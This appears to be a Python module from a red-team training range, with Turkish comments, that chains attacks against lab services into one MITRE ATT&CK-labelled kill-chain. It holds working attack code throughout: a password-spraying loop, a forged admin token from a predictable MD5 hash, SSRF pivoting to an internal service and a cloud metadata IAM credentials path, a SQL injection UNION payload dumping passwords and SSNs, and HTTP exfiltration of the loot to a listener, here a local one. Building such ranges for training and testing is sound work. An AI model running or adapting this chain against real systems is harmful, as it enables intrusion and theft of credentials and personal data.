"""
redteam/chain.py - Cok asamali zincir senaryosu (kill-chain).

Tekil zayifliklarin nasil tek bir tam-ele-gecirme akisina zincirlendigini
gosterir. Asamalar MITRE ATT&CK taktik adlariyla etiketlenir. Her sey kapali
devre: veri, poligonun kendi hedeflerinden alinir ve YEREL bir toplayiciya
(127.0.0.1) cikarilir.
"""
from __future__ import annotations

import hashlib
import re
from typing import Dict

import requests

from .base import Attack, AttackResult, Step

INTERNAL = "http://127.0.0.1:5002"


class ChainScenario(Attack):
    id = "chain"
    name = "Zincir senaryosu (recon -> erisim -> yetki -> pivot -> toplama -> cikarma)"
    tier = "A"
    treatment = "CANLI"
    desc = ("Poligondaki tekil zayifliklari tek bir kill-chain'de birlestirir; "
            "toplanan veriyi kapali-devre yerel toplayiciya cikarir.")

    def run(self, targets: Dict[str, str]) -> AttackResult:
        web, auth = targets["webapp"], targets["auth"]
        r = AttackResult(self.name, False)

        # --- 1) Reconnaissance ---
        alive = []
        for name, base in targets.items():
            try:
                requests.get(base + "/", timeout=3)
                alive.append(name)
            except requests.RequestException:
                pass
        r.steps.append(Step("1. Kesif (Reconnaissance)",
                            "Ayakta servisler: " + ", ".join(alive)))

        # --- 2) Ilk erisim (Credential Access): parola serpme ---
        foothold = None
        for u in ["carol", "bob", "dave", "alice"]:
            for p in ["123456", "password", "qwerty", "Summer2024"]:
                resp = requests.post(auth + "/login",
                                     json={"username": u, "password": p}, timeout=5)
                if resp.status_code == 200 and resp.json().get("success"):
                    foothold = (u, p)
                    break
            if foothold:
                break
        if not foothold:
            r.note = "Ilk erisim saglanamadi."
            return r
        r.steps.append(Step("2. Ilk erisim (Credential Access)",
                            "Dusuk-yetkili hesap: {}:{}".format(*foothold)))
        r.loot.append("foothold: {}:{}".format(*foothold))

        # --- 3) Yetki yukseltme (Privilege Escalation): tahmin edilebilir token ---
        admin_token = hashlib.md5(b"admin").hexdigest()[:16]
        me = requests.get(auth + "/me",
                          headers={"Authorization": "Bearer " + admin_token}, timeout=5)
        if not (me.status_code == 200 and me.json().get("role") == "admin"):
            r.note = "Yetki yukseltme basarisiz (foothold ile devam)."
        else:
            r.steps.append(Step("3. Yetki yukseltme (Privilege Escalation)",
                                "Tahmin edilebilir token ile admin oturumu."))
            r.loot.append("admin token: " + admin_token)

        # --- 4) Ic pivot (Lateral Movement): web SSRF -> ic servis ---
        piv = requests.get(web + "/fetch", params={"url": INTERNAL + "/"}, timeout=8)
        r.steps.append(Step("4. Ic pivot (Lateral Movement)",
                            "Web SSRF ile ic servise ({}) ulasildi.".format(INTERNAL)))

        # --- 5) Toplama (Collection): DB dokumu + ic IAM kimlik bilgisi ---
        payload = ("' UNION SELECT id, password, ssn FROM users "
                   "WHERE username='admin' -- ")
        dump = requests.post(web + "/login",
                             data={"username": payload, "password": "x"}, timeout=6)
        m = re.search(r"Hosgeldin (.*?) \(role=(.*?)\)", dump.text)
        if m:
            r.loot.append("DB admin parola='{}' ssn='{}'".format(m.group(1), m.group(2)))
        iam = requests.get(web + "/fetch", params={
            "url": INTERNAL + "/latest/meta-data/iam/security-credentials/lab-admin-role"},
            timeout=8)
        if "AccessKeyId" in iam.text:
            r.loot.append("Ic IAM kimlik bilgisi (sahte): " + iam.text.strip()[:80])
        r.steps.append(Step("5. Toplama (Collection)",
                            "DB kaydi + ic IAM kimlik bilgisi toplandi."))

        # --- 6) Disari cikarma (Exfiltration): kapali-devre yerel toplayici ---
        exfil_ok = self._exfiltrate(r.loot)
        r.steps.append(Step("6. Disari cikarma (Exfiltration)",
                            "{} kayit yerel toplayiciya (127.0.0.1) cikarildi.".format(
                                len(r.loot)) if exfil_ok else "toplayici baslamadi"))

        r.success = bool(r.loot) and exfil_ok
        r.note = ("Zincir tamamlandi: kesif -> erisim -> yetki -> pivot -> toplama "
                  "-> cikarma. {} kayit ele gecirildi (kapali devre).".format(len(r.loot)))
        return r

    def _exfiltrate(self, loot) -> bool:
        # Kapali-devre kanit: verinin bir kanaldan cikarilabildigini yerel bir
        # toplayiciyla gosterir (127.0.0.1). Dis sisteme gitmez.
        try:
            from scanner.oob import OOBListener
        except Exception:  # noqa: BLE001
            return False
        oob = OOBListener(host="127.0.0.1", port=0).start()
        try:
            tokens = []
            for i, item in enumerate(loot):
                # Her kaydi benzersiz bir token ile toplayiciya sizdir.
                token = hashlib.md5("{}:{}".format(i, item).encode()).hexdigest()[:12]
                try:
                    requests.post(oob.url_for(token),
                                  data=item.encode("utf-8", "replace"), timeout=3)
                    tokens.append(token)
                except requests.RequestException:
                    pass
            # Kanit: gonderilen her kayit toplayici tarafindan gercekten alindi mi?
            return bool(tokens) and all(oob.was_hit(t) for t in tokens)
        finally:
            oob.stop()
